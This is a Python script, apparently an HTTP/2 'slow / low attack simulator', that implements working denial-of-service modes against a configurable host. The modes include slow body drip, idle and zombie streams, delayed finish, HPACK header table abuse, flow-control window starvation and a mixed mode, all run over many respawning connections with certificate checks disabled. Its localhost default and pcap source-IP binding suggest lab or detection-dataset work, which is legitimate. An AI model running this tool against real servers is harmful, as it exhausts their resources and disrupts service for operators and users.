import socket
import ssl
import time
import argparse
import asyncio
import logging
from collections import Counter

from h2.connection import H2Connection
from h2.config import H2Configuration
from h2.events import StreamEnded, ResponseReceived, DataReceived, WindowUpdated

# -------------------------------------------------
# Logging Configuration
# -------------------------------------------------
logging.basicConfig(
    level=logging.DEBUG, # Changed to DEBUG to see the slow body progress
    format="%(asctime)s [%(levelname)s] %(message)s",
    datefmt="%H:%M:%S"
)
logger = logging.getLogger("h2_attack")

# Global counters for monitoring
stats = Counter({
    "connections_attempted": 0,
    "connections_established": 0,
    "connections_closed": 0,
    "connections_failed": 0,
    "active_connections": 0
})

async def monitor_stats():
    """Periodically log statistics about the attack"""
    while True:
        await asyncio.sleep(2)
        logger.info(
            f"STATS | Active: {stats['active_connections']} | "
            f"Est: {stats['connections_established']} | "
            f"Closed: {stats['connections_closed']} | "
            f"Failed: {stats['connections_failed']}"
        )

# -------------------------------------------------
# Arguments
# -------------------------------------------------
parser = argparse.ArgumentParser("HTTP/2 Slow / Low Attack Simulator")

parser.add_argument("--host", default="localhost")
parser.add_argument("--port", type=int, default=8443)
parser.add_argument("--path", default="/api/data")
parser.add_argument("--method", default="GET")

parser.add_argument(
    "--mode",
    choices=[
        "normal",
        "slow_body",
        "idle_stream",
        "delayed_finish",
        "slow_headers",
        "header_table_abuse",
        "zombie_streams",
        "window_starvation",
        "tiny_window",
        "mixed_low_slow",
    ],
    default="normal",
)

parser.add_argument("--conns", type=int, default=1, help="TCP connections")
parser.add_argument("--streams", type=int, default=1, help="Streams per connection")

parser.add_argument("--body_size", type=int, default=5 * 1024 * 1024)
parser.add_argument("--chunk_size", type=int, default=1024)
parser.add_argument("--delay", type=float, default=1.0)
parser.add_argument("--source_ip", default=None, help="Source IP address to bind to (for pcap identification)")

args = parser.parse_args()

# -------------------------------------------------
# Helper: Build standard API headers
# -------------------------------------------------
def api_headers():
    """Build standard API headers for the configured route"""
    headers = [
        (":method", args.method),
        (":path", args.path),
        (":scheme", "https"),
        (":authority", args.host),
    ]
    # Methods that typically have request bodies
    if args.method.upper() in ("POST", "PUT", "PATCH"):
        headers.append(("content-length", str(args.body_size)))
        headers.append(("content-type", "application/json"))
    return headers

# -------------------------------------------------
# Helper function to create connection with source IP binding
# -------------------------------------------------
async def create_connection_with_source_ip(host: str, port: int, context: ssl.SSLContext, source_ip: str = None):
    """Create an SSL connection, optionally binding to a source IP address (for Docker/Linux)
    
    In Docker, the source IP must be assigned to the container's network interface.
    This is typically done via docker-compose ipv4_address configuration.
    All connections will use this source IP, making them easily identifiable in pcap files.
    """
    if source_ip:
        # Resolve hostname to IP
        try:
            target_ip = socket.gethostbyname(host)
        except Exception:
            target_ip = host
        
        # Create raw socket and bind to source IP
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        
        # Bind to source IP
        try:
            sock.bind((source_ip, 0))
        except OSError as e:
            sock.close()
            raise Exception(f"Failed to bind to source IP {source_ip}: {e}")
        
        # Use async connect (Linux/Docker supports this)
        sock.setblocking(False)
        loop = asyncio.get_event_loop()
        try:
            await loop.sock_connect(sock, (target_ip, port))
        except Exception as e:
            sock.close()
            raise Exception(f"Failed to connect to {target_ip}:{port}: {e}")
        
        # SSL handshake - use blocking mode for handshake
        sock.setblocking(True)
        try:
            sock_ssl = context.wrap_socket(sock, server_hostname=host)
        except Exception as e:
            sock.close()
            raise Exception(f"SSL handshake failed: {e}")
        
        # Make non-blocking for asyncio
        sock_ssl.setblocking(False)
        
        # Create transport - _make_socket_transport signature: (sock, protocol, waiter=None, extra=None)
        # Error says it takes 3-4 args but 5 were given, so we should only pass sock and protocol
        reader = asyncio.StreamReader(limit=65535)
        protocol = asyncio.StreamReaderProtocol(reader)
        
        # Call with just sock and protocol (waiter and extra are optional)
        transport = loop._make_socket_transport(sock_ssl, protocol)
        writer = asyncio.StreamWriter(transport, protocol, reader, loop)
        
        return reader, writer
    else:
        # Use standard connection method
        return await asyncio.open_connection(host, port, ssl=context)
# -------------------------------------------------
# Async Worker (one TCP connection)
# -------------------------------------------------
async def run_connection(conn_id: int, context: ssl.SSLContext):
    stats["connections_attempted"] += 1
    is_active = False
    try:
        logger.debug(f"[conn {conn_id}] Starting connection...")
        if args.source_ip:
            logger.debug(f"[conn {conn_id}] Binding to source IP: {args.source_ip}")
        
        reader, writer = await create_connection_with_source_ip(
            args.host, args.port, context, args.source_ip
        )
        
        # Check ALPN
        ssl_obj = writer.get_extra_info('ssl_object')
        if ssl_obj and ssl_obj.selected_alpn_protocol() != "h2":
             logger.error(f"[conn {conn_id}] ALPN negotiation failed: {ssl_obj.selected_alpn_protocol()}")
             stats["connections_failed"] += 1
             return

        stats["connections_established"] += 1
        stats["active_connections"] += 1
        is_active = True

        config = H2Configuration(client_side=True)
        h2 = H2Connection(config=config)
        h2.initiate_connection()
        writer.write(h2.data_to_send())
        await writer.drain()

        # -------------------------------------------------
        # NORMAL MODE (Single Request)
        # -------------------------------------------------
        if args.mode == "normal":
            # Send HEADERS for a single stream
            sid = h2.get_next_available_stream_id()
            headers = [
                (":method", args.method),
                (":path", args.path),
                (":scheme", "https"),
                (":authority", args.host),
            ]
            # Methods that typically have request bodies
            if args.method.upper() in ("POST", "PUT", "PATCH"):
                headers.append(("content-length", str(args.body_size)))
                headers.append(("content-type", "application/octet-stream"))

            end_stream = (args.method.upper() == "GET")
            h2.send_headers(sid, headers, end_stream=end_stream)
            writer.write(h2.data_to_send())
            await writer.drain()

            start_time = time.time()
            
            # Send BODY if method supports request body
            if args.method.upper() in ("POST", "PUT", "PATCH"):
                h2.send_data(sid, b"a" * args.body_size, end_stream=True)
                writer.write(h2.data_to_send())
                await writer.drain()

            # Wait for RESPONSE
            response_data = {"status": None, "body": b""}
            while True:
                data = await reader.read(65535)
                if not data:
                    break
                    
                events = h2.receive_data(data)
                for ev in events:
                    if isinstance(ev, ResponseReceived):
                         for k, v in ev.headers:
                             if k == b":status":
                                 response_data["status"] = v.decode()
                    elif isinstance(ev, DataReceived):
                        response_data["body"] += ev.data
                    elif isinstance(ev, StreamEnded):
                        duration = time.time() - start_time
                        logger.info(
                            f"[conn {conn_id}] Normal Request Finished. "
                            f"Status: {response_data['status']} | Duration: {duration:.4f}s | "
                            f"Body: {response_data['body'][:50]!r}..."
                        )
                        writer.close()
                        return
                
                to_send = h2.data_to_send()
                if to_send:
                    writer.write(to_send)
                    await writer.drain()
            return

        # -------------------------------------------------
        # ATTACK MODES (Multiple Streams)
        # Common stream creation for original attack modes only
        # New attack modes (slow_headers, header_table_abuse, etc.) create their own streams
        # -------------------------------------------------
        streams = []
        # Only create common streams for original attack modes
        if args.mode in ["idle_stream", "slow_body", "delayed_finish"]:
            for _ in range(args.streams):
                sid = h2.get_next_available_stream_id()
                headers = [
                    (":method", args.method),
                    (":path", args.path),
                    (":scheme", "https"),
                    (":authority", args.host),
                ]
                # Methods that typically have request bodies
                if args.method.upper() in ("POST", "PUT", "PATCH"):
                    headers.append(("content-length", str(args.body_size)))
                    headers.append(("content-type", "application/octet-stream"))

                # In attack modes, we usually want end_stream=False initially for POST
                # For GET in slow attacks, it depends (maybe idle stream)
                end_stream = False  # Attack modes keep streams open
            
                h2.send_headers(sid, headers, end_stream=end_stream)
                streams.append({"id": sid, "sent": 0, "start_time": time.time()})

            writer.write(h2.data_to_send())
            await writer.drain()
            logger.info(f"[conn {conn_id}] Established with {len(streams)} streams. Mode: {args.mode}")

        # -------------------------------------------------
        # IDLE STREAM ATTACK
        # -------------------------------------------------

        # -------------------------------------------------
        # IDLE STREAM ATTACK
        # -------------------------------------------------
        if args.mode == "idle_stream":
            logger.info(f"[conn {conn_id}] Entering idle loop")
            while True:
                # Read to detect if server closes connection
                try:
                    data = await asyncio.wait_for(reader.read(1024), timeout=5.0)
                    if not data:
                        logger.info(f"[conn {conn_id}] Server closed connection (EOF)")
                        break
                except asyncio.TimeoutError:
                    # Connection alive
                    pass
                except Exception as e:
                     logger.info(f"[conn {conn_id}] Connection lost: {e}")
                     break

        # -------------------------------------------------
        # SLOW BODY ATTACK
        # -------------------------------------------------
        if args.mode == "slow_body":
            logger.info(f"[conn {conn_id}] Starting slow body transmission")
            while True:
                active = False
                for s in streams:
                    if s["sent"] >= args.body_size:
                        continue

                    remaining = args.body_size - s["sent"]
                    chunk = b"a" * min(args.chunk_size, remaining)

                    window = h2.local_flow_control_window(s["id"])
                    max_frame = h2.max_outbound_frame_size
                    allowed = min(len(chunk), window, max_frame)

                    if allowed > 0:
                        h2.send_data(s["id"], chunk[:allowed], end_stream=False)
                        s["sent"] += allowed
                        active = True
                        logger.debug(f"[conn {conn_id}] stream {s['id']} sent {allowed} bytes. Total sent: {s['sent']}/{args.body_size}")
                
                if active:
                    writer.write(h2.data_to_send())
                    await writer.drain()
                    # Log the delay to show "slowness"
                    logger.debug(f"[conn {conn_id}] Sleeping for {args.delay}s...")
                    await asyncio.sleep(args.delay)
                else:
                    logger.info(f"[conn {conn_id}] All streams finished sending body")
                    break
            
            # Keep open
            logger.info(f"[conn {conn_id}] Holding connection open")
            while True:
                # Read to detect if server closes connection
                try:
                    data = await asyncio.wait_for(reader.read(1024), timeout=5.0)
                    if not data:
                        logger.info(f"[conn {conn_id}] Server closed connection (EOF)")
                        break
                    # If we get data, it might be response or frames, just ignore for now
                except asyncio.TimeoutError:
                    # No data read, connection is still technically open (or silent death)
                    # We continue holding it
                    pass
                except Exception as e:
                     logger.info(f"[conn {conn_id}] Connection lost: {e}")
                     break

        # -------------------------------------------------
        # DELAYED FINISH
        # -------------------------------------------------
        if args.mode == "delayed_finish":
            logger.info(f"[conn {conn_id}] Sending partial body (delayed finish)")
            bytes_to_send = args.body_size - args.chunk_size
            for s in streams:
                # Send almost everything but keep the last chunk
                # We must chunk it to respect flow control window (default 65535)
                sent = 0
                
                while sent < bytes_to_send:
                    # Determine chunk size based on flow control
                    window = h2.local_flow_control_window(s["id"])
                    max_frame = h2.max_outbound_frame_size
                    # Use larger chunks for speed (16KB), but respect window
                    remaining = bytes_to_send - sent
                    chunk_len = min(16384, remaining, window, max_frame)
                    
                    if chunk_len > 0:
                        h2.send_data(s["id"], b"a" * chunk_len, end_stream=False)
                        sent += chunk_len
                        # Send immediately (no delay - this is fast sending)
                        writer.write(h2.data_to_send())
                        await writer.drain()
                    else:
                        # Window exhausted, read for window updates
                        try:
                            data = await asyncio.wait_for(reader.read(65535), timeout=0.1)
                            if data:
                                events = h2.receive_data(data)
                                # Process window updates if any
                                for ev in events:
                                    if isinstance(ev, WindowUpdated):
                                        # Window updated, continue
                                        pass
                        except asyncio.TimeoutError:
                            # No window update, wait a tiny bit and retry
                            await asyncio.sleep(0.01)

            logger.info(f"[conn {conn_id}] Holding connection open before finish (sent {bytes_to_send}/{args.body_size}, missing {args.chunk_size} bytes)")
            while True:
                # Read to detect if server closes connection
                try:
                    data = await asyncio.wait_for(reader.read(1024), timeout=5.0)
                    if not data:
                        logger.info(f"[conn {conn_id}] Server closed connection (EOF)")
                        break
                except asyncio.TimeoutError:
                    # Connection alive
                    pass
                except Exception as e:
                     logger.info(f"[conn {conn_id}] Connection lost: {e}")
                     break

        # -------------------------------------------------
        # SLOW HEADERS ATTACK (CONTINUATION drip)
        # -------------------------------------------------
        if args.mode == "slow_headers":
            sid = h2.get_next_available_stream_id()
            headers = api_headers()
            
            # Send headers WITHOUT ending them (end_stream=False)
            h2.send_headers(sid, headers, end_stream=False)
            writer.write(h2.data_to_send())
            await writer.drain()
            
            logger.info(f"[conn {conn_id}] Slow HEADERS drip - keeping stream in HEADERS state")
            
            # Keep connection alive but never finish headers or send data
            while True:
                try:
                    data = await asyncio.wait_for(reader.read(1024), timeout=5.0)
                    if not data:
                        logger.info(f"[conn {conn_id}] Server closed connection (EOF)")
                        break
                except asyncio.TimeoutError:
                    # Connection alive, continue waiting
                    await asyncio.sleep(args.delay)
                except Exception as e:
                    logger.info(f"[conn {conn_id}] Connection lost: {e}")
                    break

        # -------------------------------------------------
        # HPACK HEADER TABLE ABUSE
        # -------------------------------------------------
        if args.mode == "header_table_abuse":
            logger.info(f"[conn {conn_id}] HPACK header table abuse")
            
            for i in range(args.streams):
                sid = h2.get_next_available_stream_id()
                headers = api_headers()
                
                # Add unique headers to defeat HPACK compression
                # Each header is unique, preventing compression
                for j in range(50):
                    headers.append((f"x-abuse-{i}-{j}", "A" * 50))
                
                # Send headers and end stream immediately
                h2.send_headers(sid, headers, end_stream=True)
            
            writer.write(h2.data_to_send())
            await writer.drain()
            logger.info(f"[conn {conn_id}] Sent {args.streams} streams with high header entropy")
            
            # Keep connection alive
            while True:
                try:
                    data = await asyncio.wait_for(reader.read(1024), timeout=5.0)
                    if not data:
                        logger.info(f"[conn {conn_id}] Server closed connection (EOF)")
                        break
                except asyncio.TimeoutError:
                    await asyncio.sleep(5)
                except Exception as e:
                    logger.info(f"[conn {conn_id}] Connection lost: {e}")
                    break

        # -------------------------------------------------
        # ZOMBIE STREAMS (Max concurrent starvation)
        # -------------------------------------------------
        if args.mode == "zombie_streams":
            logger.info(f"[conn {conn_id}] Zombie stream starvation")
            
            # Open maximum number of streams without sending data
            zombie_streams = []
            for _ in range(args.streams):
                sid = h2.get_next_available_stream_id()
                headers = api_headers()
                h2.send_headers(sid, headers, end_stream=False)
                zombie_streams.append(sid)
            
            writer.write(h2.data_to_send())
            await writer.drain()
            logger.info(f"[conn {conn_id}] Opened {len(zombie_streams)} zombie streams")
            
            # Keep alive forever - streams never complete
            while True:
                try:
                    data = await asyncio.wait_for(reader.read(1024), timeout=5.0)
                    if not data:
                        logger.info(f"[conn {conn_id}] Server closed connection (EOF)")
                        break
                except asyncio.TimeoutError:
                    await asyncio.sleep(5)
                except Exception as e:
                    logger.info(f"[conn {conn_id}] Connection lost: {e}")
                    break

        # -------------------------------------------------
        # WINDOW STARVATION (Server blocked)
        # -------------------------------------------------
        if args.mode == "window_starvation":
            sid = h2.get_next_available_stream_id()
            headers = api_headers()
            h2.send_headers(sid, headers, end_stream=True)
            writer.write(h2.data_to_send())
            await writer.drain()
            
            logger.info(f"[conn {conn_id}] Window starvation - no WINDOW_UPDATE sent")
            
            # Never send WINDOW_UPDATE, blocking server's outbound data
            while True:
                try:
                    data = await asyncio.wait_for(reader.read(1024), timeout=5.0)
                    if not data:
                        logger.info(f"[conn {conn_id}] Server closed connection (EOF)")
                        break
                    # Process data but don't send WINDOW_UPDATE
                    events = h2.receive_data(data)
                    # Intentionally don't send WINDOW_UPDATE to starve server
                except asyncio.TimeoutError:
                    await asyncio.sleep(5)
                except Exception as e:
                    logger.info(f"[conn {conn_id}] Connection lost: {e}")
                    break

        # -------------------------------------------------
        # TINY WINDOW OSCILLATION
        # -------------------------------------------------
        if args.mode == "tiny_window":
            sid = h2.get_next_available_stream_id()
            headers = api_headers()
            h2.send_headers(sid, headers, end_stream=True)
            writer.write(h2.data_to_send())
            await writer.drain()
            
            logger.info(f"[conn {conn_id}] Tiny window oscillation - reading responses in minimal chunks")
            
            # Read server responses in tiny chunks, forcing frequent small WINDOW_UPDATE frames
            # The h2 library will automatically send WINDOW_UPDATE, but by reading in tiny chunks
            # we force many small updates instead of fewer large ones
            while True:
                try:
                    # Read in very small chunks (1-10 bytes) to force many WINDOW_UPDATE frames
                    data = await asyncio.wait_for(reader.read(10), timeout=0.1)
                    if not data:
                        logger.info(f"[conn {conn_id}] Server closed connection (EOF)")
                        break
                    
                    # Process the tiny chunk - h2 will auto-send small WINDOW_UPDATE
                    events = h2.receive_data(data)
                    to_send = h2.data_to_send()
                    if to_send:
                        writer.write(to_send)
                        await writer.drain()
                    
                    # Small delay to create oscillation pattern
                    await asyncio.sleep(args.delay)
                    
                except asyncio.TimeoutError:
                    # No data available, continue
                    await asyncio.sleep(0.1)
                except Exception as e:
                    logger.info(f"[conn {conn_id}] Connection lost: {e}")
                    break

        # -------------------------------------------------
        # MIXED LOW-AND-SLOW (Combined attack)
        # -------------------------------------------------
        if args.mode == "mixed_low_slow":
            logger.info(f"[conn {conn_id}] Mixed low-and-slow attack")
            
            mixed_streams = []
            for i in range(args.streams):
                sid = h2.get_next_available_stream_id()
                headers = api_headers()
                h2.send_headers(sid, headers, end_stream=False)
                mixed_streams.append({"id": sid, "type": i % 3, "sent": 0})
            
            writer.write(h2.data_to_send())
            await writer.drain()
            
            # Apply different attack patterns per stream
            while True:
                active = False
                for s in mixed_streams:
                    if s["type"] == 0:
                        # Slow body: send tiny chunks slowly
                        if s["sent"] < args.body_size:
                            chunk = b"a" * min(args.chunk_size, args.body_size - s["sent"])
                            window = h2.local_flow_control_window(s["id"])
                            allowed = min(len(chunk), window, h2.max_outbound_frame_size)
                            if allowed > 0:
                                h2.send_data(s["id"], chunk[:allowed], end_stream=False)
                                s["sent"] += allowed
                                active = True
                    elif s["type"] == 1:
                        # Zombie: do nothing, keep stream idle
                        pass
                    else:
                        # Delayed finish: send partial data
                        if s["sent"] == 0:
                            partial = min(1024, args.body_size - args.chunk_size)
                            h2.send_data(s["id"], b"a" * partial, end_stream=False)
                            s["sent"] = partial
                            active = True
                
                if active:
                    writer.write(h2.data_to_send())
                    await writer.drain()
                    await asyncio.sleep(args.delay)
                else:
                    # All streams in final state, keep connection alive
                    await asyncio.sleep(2)
                
                # Check for connection closure
                try:
                    data = await asyncio.wait_for(reader.read(1024), timeout=1.0)
                    if not data:
                        logger.info(f"[conn {conn_id}] Server closed connection (EOF)")
                        break
                except asyncio.TimeoutError:
                    pass
                except Exception as e:
                    logger.info(f"[conn {conn_id}] Connection lost: {e}")
                    break

    except Exception as e:
        logger.error(f"[conn {conn_id}] Error: {e}")
        stats["connections_failed"] += 1
    finally:
        if is_active:
            stats["active_connections"] -= 1
            stats["connections_closed"] += 1

async def main():
    logger.info(f"Loop: {asyncio.get_event_loop().__class__.__name__}")
    logger.info(f"[+] Mode        : {args.mode}")
    logger.info(f"[+] Target      : https://{args.host}:{args.port}{args.path}")
    logger.info(f"[+] Connections : {args.conns}")
    logger.info(f"[+] Streams/Conn: {args.streams}")
    if args.source_ip:
        logger.info(f"[+] Source IP   : {args.source_ip}")

    # Create SSL context once
    context = ssl.create_default_context()
    context.check_hostname = False
    context.verify_mode = ssl.CERT_NONE
    context.set_alpn_protocols(["h2"])

    tasks = []
    # Start monitor task
    monitor_task = asyncio.create_task(monitor_stats())
    
    for i in range(args.conns):
        # We wrap the connection runner in a loop to respawn it if it dies
        async def keep_alive_worker(cid, ctx):
            while True:
                await run_connection(cid, ctx)
                # If run_connection returns, it means the connection died.
                # We wait a bit and restart it to maintain concurrency.
                await asyncio.sleep(0.5)

        tasks.append(asyncio.create_task(keep_alive_worker(i, context)))
    
    await asyncio.gather(*tasks)
    monitor_task.cancel()

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        pass